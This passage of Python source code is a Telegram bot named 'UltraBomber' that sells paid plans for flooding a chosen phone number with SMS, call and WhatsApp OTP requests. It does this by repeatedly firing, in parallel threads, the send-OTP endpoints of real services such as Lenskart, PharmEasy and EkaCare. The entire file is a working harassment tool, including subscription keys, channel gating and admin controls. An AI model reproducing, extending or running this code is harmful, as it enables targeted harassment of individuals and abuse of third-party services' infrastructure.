        ApiConfig("EkaCare_WhatsApp", "https://auth.eka.care/auth/init", "POST", {"Content-Type": "application/json"}, '{"payload":{"allowWhatsapp":true,"mobile":"+91{phone}"},"type":"mobile"}', "whatsapp"),
        ApiConfig("Lenskart", "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "POST", {"Content-Type": "application/json"}, '{"phoneCode":"+91","telephone":"{phone}"}', "sms"),
        ApiConfig("PharmEasy", "https://pharmeasy.in/api/v2/auth/send-otp", "POST", {"Content-Type": "application/json"}, '{"phone":"{phone}"}', "sms"),
    ]
    for item in RAW_DICT_APIS:
        apis.append(
            ApiConfig(
                name=item["name"],
                url=item["url"],
                method=item.get("method", "GET"),
                headers=item.get("headers"),
                body=item.get("data"),
                category="sms",
            )
        )
    return apis


ALL_APIS = get_all_apis()
CALL_APIS = [a for a in ALL_APIS if a.category == "call"]
SMS_APIS = [a for a in ALL_APIS if a.category == "sms"]
WHATSAPP_APIS = [a for a in ALL_APIS if a.category == "whatsapp"]


class UltraBomber:
    def __init__(self):
        self.sessions = {}
        self.lock = threading.Lock()
        self.executor = ThreadPoolExecutor(max_workers=MAX_WORKERS)
        self.sms_executor = ThreadPoolExecutor(max_workers=SMS_MAX_WORKERS)
        self.http_session = requests.Session()

    def _fire_api(self, api, phone):
        try:
            req = api.build_request(phone)
            resp = self.http_session.send(req.prepare(), timeout=10, allow_redirects=False)
            return api.name, resp.status_code, len(resp.content)
        except Exception:
            return api.name, 0, 0

    def _run_round(self, phone, apis, is_sms=False):
        executor = self.sms_executor if is_sms else self.executor
        futures = [executor.submit(self._fire_api, api, phone) for api in apis]
        ok = fail = 0
        for f in as_completed(futures):
            _, status, size = f.result()
            if 200 <= status < 400 and size > 0:
                ok += 1
            else:
                fail += 1
        return ok, fail

    def _worker(self, chat_id, stop_event):
        with self.lock:
            info = self.sessions.get(chat_id)
            if not info:
                return
            phone, mode = info["phone"], info["mode"]

        apis = (
            CALL_APIS
            if mode == "call"
            else WHATSAPP_APIS
            if mode == "whatsapp"
            else SMS_APIS
            if mode == "sms"
            else ALL_APIS
        )
        round_num = 0
        while not stop_event.is_set():
            round_num += 1
            ok, fail = self._run_round(phone, apis, is_sms=(mode == "sms"))
            with self.lock:
                if chat_id in self.sessions:
                    s = self.sessions[chat_id]["stats"]
                    s["ok"] += ok
                    s["fail"] += fail
                    s["rounds"] += 1
                    s["total"] += ok + fail
            if round_num % 5 == 0:
                with self.lock:
                    s = dict(self.sessions.get(chat_id, {}).get("stats", {}))
                if s:
                    elapsed = str(datetime.now() - s["start_time"]).split(".")[0]
                    pct = (s["ok"] / max(s["total"], 1)) * 100
                    filled = int(20 * pct / 100)
                    bar = "▰" * filled + "▱" * (20 - filled)
                    markup = types.InlineKeyboardMarkup()
                    markup.add(types.InlineKeyboardButton("🛑 STOP BOMBING", callback_data="stop_bombing"))
                    send_quoted(
                        chat_id,
                        f"{p_emoji('🔥')} <b>{esc(small_caps('Bombing Active'))}</b>\n"
                        f"{p_emoji('🎯')} <code>{esc(phone)}</code>\n"
                        f"{p_emoji('✅')} Hits: <b>{s['ok']}/{s['total']}</b>\n"
                        f"{p_emoji('📋')} <code>[{bar}]</code> <b>{pct:.1f}%</b>\n"
                        f"{p_emoji('🕒')} Elapsed: <b>{esc(elapsed)}</b>",
                        reply_markup=markup,
                    )
            time.sleep(SMS_DELAY_BETWEEN_ROUNDS if mode == "sms" else DELAY_BETWEEN_ROUNDS)

    def start(self, chat_id, phone, mode, username=None):
        with self.lock:
            if chat_id in self.sessions:
                return False, f"{p_emoji('⚠️')} Already running! Pehle Stop karein."
            if chat_id not in ADMIN_IDS and not admin_db.is_admin(chat_id) and not admin_db.get_subscription(chat_id):
                return False, f"{p_emoji('❌')} Active plan nahi hai."
            admin_db.track_user(chat_id, username, phone, mode)
            stop_event = threading.Event()
            self.sessions[chat_id] = {
                "phone": phone,
                "mode": mode,
                "stop_event": stop_event,
                "stats": {"ok": 0, "fail": 0, "rounds": 0, "total": 0, "start_time": datetime.now()},
            }
            threading.Thread(target=self._worker, args=(chat_id, stop_event), daemon=True).start()
            markup = types.InlineKeyboardMarkup()
            markup.add(types.InlineKeyboardButton("🛑 STOP BOMBING", callback_data="stop_bombing"))
            send_animated_quoted(
                chat_id,
                "Initiating Engine",
                f"{p_emoji('🎉')} <b>{esc(small_caps('Bombing Started'))}</b>\n"
                f"{p_emoji('🎯')} Target: <code>{esc(phone)}</code>\n"
                f"{p_emoji('⚡')} Mode: <b>{esc(mode.upper())}</b>",
                reply_markup=markup,
            )
            return True, f"{p_emoji('🔥')} <b>{esc(mode.upper())}</b> started for <code>{esc(phone)}</code>"

    def stop(self, chat_id):
        with self.lock:
            sess = self.sessions.pop(chat_id, None)
            if not sess:
                return False, f"{p_emoji('❌')} Koi active session nahi hai."
            sess["stop_event"].set()
            s = sess["stats"]
            elapsed = str(datetime.now() - s["start_time"]).split(".")[0]
            admin_db.update_stats(chat_id, s["ok"], s["fail"], s["rounds"], s["total"])
            return True, (
                f"{p_emoji('🏆')} <b>{esc(small_caps('Bombing Complete'))}</b>\n"
                f"{p_emoji('✅')} Hits: <b>{s['ok']}/{s['total']}</b>\n"
                f"{p_emoji('🕒')} Duration: <b>{esc(elapsed)}</b>\n"
                f"{p_emoji('🔄')} Rounds: <b>{s['rounds']}</b>"
            )

    def get_status(self, chat_id):
        with self.lock:
            s = self.sessions.get(chat_id)
            if not s:
                return None
            return {
                "phone": s["phone"],
                "mode": s["mode"],
                "ok": s["stats"]["ok"],
                "total": s["stats"]["total"],
                "elapsed": str(datetime.now() - s["stats"]["start_time"]).split(".")[0],
            }

    def stop_all(self):
        with self.lock:
            ids = list(self.sessions.keys())
            for cid in ids:
                sess = self.sessions.pop(cid)
                sess["stop_event"].set()
                s = sess["stats"]
                admin_db.update_stats(cid, s["ok"], s["fail"], s["rounds"], s["total"])
            return len(ids)


bomber = UltraBomber()


# ============================================================
# GUARDS & KEYBOARD
# ============================================================
def is_channel_member(user_id):
    if user_id in ADMIN_IDS:
        return True
    try:
        m = bot.get_chat_member(REQUIRED_CHANNEL, user_id)
        return m.status in ["member", "administrator", "creator"]
    except Exception:
        return admin_db.is_verified(user_id)


def join_channel_required(func):
    @functools.wraps(func)
    def wrapper(message, *args, **kwargs):
        uid = message.from_user.id if message.from_user else message.chat.id
        if not is_channel_member(uid) and uid not in ADMIN_IDS:
            markup = types.InlineKeyboardMarkup()
            markup.add(types.InlineKeyboardButton("📢 Join Channel", url=CHANNEL_LINK))
            markup.add(types.InlineKeyboardButton("✅ Joined", callback_data="check_joined"))
            reply_quoted(
                message,
                f"{p_emoji('⚠️')} <b>{esc(small_caps('Channel Required'))}</b>\n"
                f"{p_emoji('🔗')} {esc(CHANNEL_LINK)}",
                reply_markup=markup,
            )
            return
        return func(message, *args, **kwargs)

    return wrapper


def subscription_required(func):
    @functools.wraps(func)
    def wrapper(message, *args, **kwargs):
        cid = message.chat.id
        if cid not in ADMIN_IDS and not admin_db.is_admin(cid) and not admin_db.get_subscription(cid):
            markup = types.InlineKeyboardMarkup(row_width=2)
            markup.add(
                types.InlineKeyboardButton("📋 Plans", callback_data="goto_plans"),
                types.InlineKeyboardButton("🎁 Redeem", callback_data="goto_redeem"),
            )
            reply_quoted(
                message,
                f"{p_emoji('🔒')} <b>{esc(small_caps('No Active Plan'))}</b>\n"
                f"{p_emoji('🎟️')} /plans ya /redeem use karein.",
                reply_markup=markup,
            )
            return
        return func(message, *args, **kwargs)

    return wrapper


def main_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    buttons = [
        types.KeyboardButton("🔥 MIX"),
        types.KeyboardButton("💥 Bulk MIX"),
        types.KeyboardButton("📞 CALL"),
        types.KeyboardButton("📞 Fake Calling"),
        types.KeyboardButton("🛡 Protect"),
        types.KeyboardButton("🔓 Unprotect"),
        types.KeyboardButton("📊 Status"),
        types.KeyboardButton("👤 Account"),
        types.KeyboardButton("❓ Help"),
        types.KeyboardButton("📋 Plans"),
        types.KeyboardButton("🎁 Redeem"),
        types.KeyboardButton("🛑 Stop"),
    ]
    if user_id and (user_id in ADMIN_IDS or admin_db.is_admin(user_id)):
        buttons.append(types.KeyboardButton("⚙️ Admin"))
    markup.add(*buttons)
    return markup


def send_plans_view(chat_id):
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("💳 Standard - ₹99", url=f"tg://user?id={ADMIN_IDS[0]}"),
        types.InlineKeyboardButton("💳 Premium - ₹199", url=f"tg://user?id={ADMIN_IDS[0]}"),
        types.InlineKeyboardButton("💳 VIP - ₹499", url=f"tg://user?id={ADMIN_IDS[0]}"),
    )
    send_quoted(
        chat_id,
        f"{p_emoji('👑')} <b>{esc(small_caps('Plans'))}</b>\n"
        f"{p_emoji('🪙')} Standard ₹99 | {p_emoji('⭐')} Premium ₹199 | {p_emoji('💎')} VIP ₹499",
        reply_markup=markup,
    )


def start_redeem_flow(chat_id):
    admin_data[chat_id] = {"action": "redeem_waiting"}
    send_quoted(chat_id, f"{p_emoji('🎁')} Key bhejo (<code>/cancel</code> se cancel):")


# ============================================================
# BOT HANDLERS
# ============================================================
@bot.message_handler(commands=["start"])
@join_channel_required
def cmd_start(message):
    auto_react(message.chat.id, message.message_id, "start", emoji="👑")
    user = message.from_user
    name = f"{user.first_name} {user.last_name or ''}".strip() or user.username or "User"
    if admin_db.is_banned(message.chat.id):
        reply_quoted(message, f"{p_emoji('❌')} Aapko ban kar diya gaya hai.")
        return
    caption = quote_html(
        f"{p_emoji('👑')} <b>{esc(small_caps('System Gateway'))}</b> {p_emoji('✨')}\n"
        f"{p_emoji('👤')} {esc(name)} (<code>{message.chat.id}</code>)\n"
        f"{p_emoji('💎')} /plans | {p_emoji('🎁')} /redeem"
    )
    try:
        bot.send_photo(
            message.chat.id,
            WELCOME_IMAGE,
            caption=caption,
            parse_mode="HTML",
            reply_markup=main_keyboard(message.chat.id),
        )
    except Exception:
        reply_quoted(message, caption, reply_markup=main_keyboard(message.chat.id))


@bot.message_handler(func=lambda m: m.text == "❓ Help")
@join_channel_required
def btn_help(message):
    auto_react(message.chat.id, message.message_id, "help", emoji="⚡")
    reply_quoted(message, f"{p_emoji('✨')} <b>{esc(small_caps('Help'))}</b>\n{p_emoji('🔥')} MIX | {p_emoji('📞')} CALL | {p_emoji('📊')} Status | {p_emoji('🛑')} Stop")


@bot.message_handler(func=lambda m: m.text == "📊 Status")
@join_channel_required
@subscription_required
def btn_status(message):
    auto_react(message.chat.id, message.message_id, "status", emoji="⚡")
    st = bomber.get_status(message.chat.id)
    if not st:
        reply_quoted(message, f"{p_emoji('❌')} Koi active session nahi hai.", reply_markup=main_keyboard(message.chat.id))
        return
    body = (
        f"{p_emoji('📊')} <b>{esc(small_caps('Live Status'))}</b>\n"
        f"{p_emoji('🎯')} <code>{esc(st['phone'])}</code> ({esc(st['mode'].upper())})\n"
        f"{p_emoji('✅')} Hits: <b>{st['ok']}/{st['total']}</b>\n"
        f"{p_emoji('🕒')} Elapsed: <b>{esc(st['elapsed'])}</b>"
    )
    send_animated_quoted(message.chat.id, "Loading Status", body, expandable=True)


@bot.message_handler(func=lambda m: m.text == "🛑 Stop")
@join_channel_required
def btn_stop(message):
    auto_react(message.chat.id, message.message_id, "stop", emoji="🫡")
    _, msg = bomber.stop(message.chat.id)
    reply_quoted(message, msg, reply_markup=main_keyboard(message.chat.id))


@bot.message_handler(func=lambda m: m.text in ["🔥 MIX", "💥 Bulk MIX", "📞 CALL", "📞 Fake Calling"])
@join_channel_required
@subscription_required
def btn_mode(message):
    auto_react(message.chat.id, message.message_id, message.text, emoji="🔥")
    cid = message.chat.id
    mode = {"🔥 MIX": "mix", "💥 Bulk MIX": "bulk_mix", "📞 CALL": "call", "📞 Fake Calling": "call"}[message.text]
    user_data.users.setdefault(cid, {})
    phone = user_data.users[cid].get("phone")
    if not phone:
        user_data.users[cid]["pending_mode"] = mode
        reply_quoted(message, f"{p_emoji('🎯')} Pehle 10-digit number bhejo: <code>9876543210</code>")
        return
    username = message.from_user.username or message.from_user.first_name if message.from_user else None
    _, msg = bomber.start(cid, phone, "mix" if mode == "bulk_mix" else mode, username=username)
    reply_quoted(message, msg, reply_markup=main_keyboard(cid))


@bot.message_handler(func=lambda m: m.text in ["🛡 Protect", "🔓 Unprotect"])
@join_channel_required
@subscription_required
def btn_protect(message):
    auto_react(message.chat.id, message.message_id, message.text, emoji="🔥")
    reply_quoted(message, f"{p_emoji('🔒')} <b>{esc(small_caps(message.text))}</b> — Coming soon!")


@bot.message_handler(func=lambda m: m.text == "👤 Account")
@join_channel_required
@subscription_required
def btn_account(message):
    auto_react(message.chat.id, message.message_id, "account", emoji="👑")
    cid = message.chat.id
    sub = admin_db.get_subscription(cid)
    role = f"{p_emoji('👑')} Admin" if (cid in ADMIN_IDS or admin_db.is_admin(cid)) else (sub["plan"].upper() if sub else "Free")
    reply_quoted(message, f"{p_emoji('👤')} ID: <code>{cid}</code>\n{p_emoji('💎')} Plan: <b>{esc(role)}</b>", reply_markup=main_keyboard(cid))


@bot.message_handler(func=lambda m: m.text == "📋 Plans")
@join_channel_required
def btn_plans(message):
    auto_react(message.chat.id, message.message_id, "plans", emoji="👑")
    send_plans_view(message.chat.id)


@bot.message_handler(func=lambda m: m.text == "🎁 Redeem")
@join_channel_required
def btn_redeem(message):
    auto_react(message.chat.id, message.message_id, "redeem", emoji="👑")
    start_redeem_flow(message.chat.id)


EXCLUDED = ["⚙️ Admin", "/cancel", "🛡 Protect", "🔓 Unprotect", "👤 Account", "📋 Plans", "🎁 Redeem", "🛑 Stop"]


@bot.message_handler(func=lambda m: (m.text or "") not in EXCLUDED and m.chat.id not in admin_data)
@join_channel_required
@subscription_required
def handle_all(message):
    auto_react(message.chat.id, message.message_id)
    cid = message.chat.id
    digits = "".join(filter(str.isdigit, message.text or ""))
    if len(digits) >= 10:
        phone = digits[-10:]
        user_data.users.setdefault(cid, {})["phone"] = phone
        pending = user_data.users[cid].pop("pending_mode", None)
        if pending:
            username = message.from_user.username or message.from_user.first_name if message.from_user else None
            _, msg = bomber.start(cid, phone, pending, username=username)
            reply_quoted(message, msg, reply_markup=main_keyboard(cid))
        else:
            reply_quoted(message, f"{p_emoji('✅')} Phone <code>{esc(phone)}</code> set!", reply_markup=main_keyboard(cid))
        return
    reply_quoted(message, f"{p_emoji('👇')} 10-digit number bhejo ya buttons use karo.", reply_markup=main_keyboard(cid))


# ============================================================
# ADMIN & CALLBACKS
# ============================================================
@bot.message_handler(func=lambda m: m.text == "⚙️ Admin")
def btn_admin(message):
    cid = message.chat.id
    if cid not in ADMIN_IDS and not admin_db.is_admin(cid):
        return
    auto_react(cid, message.message_id, "admin", emoji="👑")
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        types.InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
        types.InlineKeyboardButton("🔑 Gen Key", callback_data="admin_genkey"),
        types.InlineKeyboardButton("🚫 Ban", callback_data="admin_ban"),
        types.InlineKeyboardButton("✅ Unban", callback_data="admin_unban"),
    )
    reply_quoted(message, f"{p_emoji('👑')} Users: <b>{admin_db.get_user_count()}</b> | Bombs: <b>{admin_db.get_total_bombs()}</b>", reply_markup=markup)


@bot.callback_query_handler(func=lambda c: c.data == "goto_plans")
def goto_plans_cb(call):
    send_plans_view(call.message.chat.id)
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda c: c.data == "goto_redeem")
def goto_redeem_cb(call):
    start_redeem_flow(call.message.chat.id)
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith("genkey_"))
def genkey_cb(call):
    cid = call.message.chat.id
    if cid not in ADMIN_IDS and not admin_db.is_admin(cid):
        return
    key = admin_db.generate_key(call.data.replace("genkey_", ""), str(cid))
    bot.edit_message_text(quote_html(f"{p_emoji('✅')} Key: <code>{esc(key)}</code>"), cid, call.message.message_id, parse_mode="HTML")
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda c: c.data == "stop_bombing")
def stop_cb(call):
    ok, msg = bomber.stop(call.message.chat.id)
    if ok:
        bot.edit_message_text(quote_html(msg), call.message.chat.id, call.message.message_id, parse_mode="HTML")
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda c: c.data == "check_joined")
def joined_cb(call):
    uid = call.from_user.id if call.from_user else call.message.chat.id
    if is_channel_member(uid):
        admin_db.verify_user(uid)
        try:
            bot.delete_message(call.message.chat.id, call.message.message_id)
        except Exception:
            pass
        send_quoted(call.message.chat.id, f"{p_emoji('✅')} Verified!", reply_markup=main_keyboard(call.message.chat.id))
    else:
        bot.answer_callback_query(call.id, "Pehle channel join karein!", show_alert=True)


@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith("admin_"))
def admin_cb(call):
    cid, mid = call.message.chat.id, call.message.message_id
    if cid not in ADMIN_IDS and not admin_db.is_admin(cid):
        return
    action = call.data.replace("admin_", "")
    if action == "genkey":
        markup = types.InlineKeyboardMarkup(row_width=1)
        markup.add(
            types.InlineKeyboardButton("Standard ₹99", callback_data="genkey_standard"),
            types.InlineKeyboardButton("Premium ₹199", callback_data="genkey_premium"),
            types.InlineKeyboardButton("VIP ₹499", callback_data="genkey_vip"),
        )
        bot.edit_message_text(quote_html(f"{p_emoji('🔑')} Choose plan:"), cid, mid, parse_mode="HTML", reply_markup=markup)
    elif action == "users":
        users = admin_db.get_all_users()
        lines = [f"{p_emoji('👥')} <b>{esc(small_caps('Users'))}</b> ({len(users)})"]
        for uid, u in list(users.items())[:10]:
            lines.append(f"• <code>{esc(uid)}</code> @{esc(u.get('username', 'Unknown'))}")
        bot.edit_message_text(quote_html("\n".join(lines), expandable=True), cid, mid, parse_mode="HTML")
    elif action in ["broadcast", "ban", "unban"]:
        admin_data[cid] = {"action": f"{action}_waiting"}
        bot.edit_message_text(quote_html(f"{p_emoji('📢')} Send <b>{esc(action)}</b> value:"), cid, mid, parse_mode="HTML")
    bot.answer_callback_query(call.id)


@bot.message_handler(func=lambda m: admin_data.get(m.chat.id, {}).get("action") in ["broadcast_waiting", "ban_waiting", "unban_waiting", "redeem_waiting"])
def handle_admin_input(message):
    cid = message.chat.id
    action = admin_data[cid]["action"]
    text = (message.text or "").strip()
    if text == "/cancel":
        admin_data.pop(cid, None)
        reply_quoted(message, f"{p_emoji('❌')} Cancelled.", reply_markup=main_keyboard(cid))
        return
    if action == "redeem_waiting":
        _, msg = admin_db.redeem_key(text.upper(), cid)
        admin_data.pop(cid, None)
        reply_quoted(message, msg, reply_markup=main_keyboard(cid))
    elif action == "broadcast_waiting":
        sent = 0
        for uid in admin_db.get_all_users():
            try:
                send_quoted(int(uid), f"{p_emoji('📢')} <b>Broadcast</b>\n{esc(text)}")
                sent += 1
            except Exception:
                pass
        admin_data.pop(cid, None)
        reply_quoted(message, f"{p_emoji('✅')} Sent to <b>{sent}</b> users.")
    elif action in ["ban_waiting", "unban_waiting"]:
        try:
            target = int(text)
            if action == "ban_waiting":
                admin_db.ban_user(target, cid)
                reply_quoted(message, f"{p_emoji('❌')} Banned <code>{target}</code>")
            else:
                admin_db.unban_user(target, cid)
                reply_quoted(message, f"{p_emoji('✅')} Unbanned <code>{target}</code>")
        except ValueError:
            reply_quoted(message, f"{p_emoji('⚠️')} Valid numeric ID bhejo.")
        admin_data.pop(cid, None)


@bot.message_handler(commands=["cancel"])
def cmd_cancel(message):
    admin_data.pop(message.chat.id, None)
    reply_quoted(message, f"{p_emoji('❌')} Cancelled.", reply_markup=main_keyboard(message.chat.id))


@bot.message_handler(commands=["plans"])
def cmd_plans(message):
    btn_plans(message)


@bot.message_handler(commands=["redeem"])
def cmd_redeem(message):
    btn_redeem(message)


if __name__ == "__main__":
    print(f"Total APIs: {len(ALL_APIS)}")
    try:
        bot.infinity_polling()
    except KeyboardInterrupt:
        bomber.stop_all()
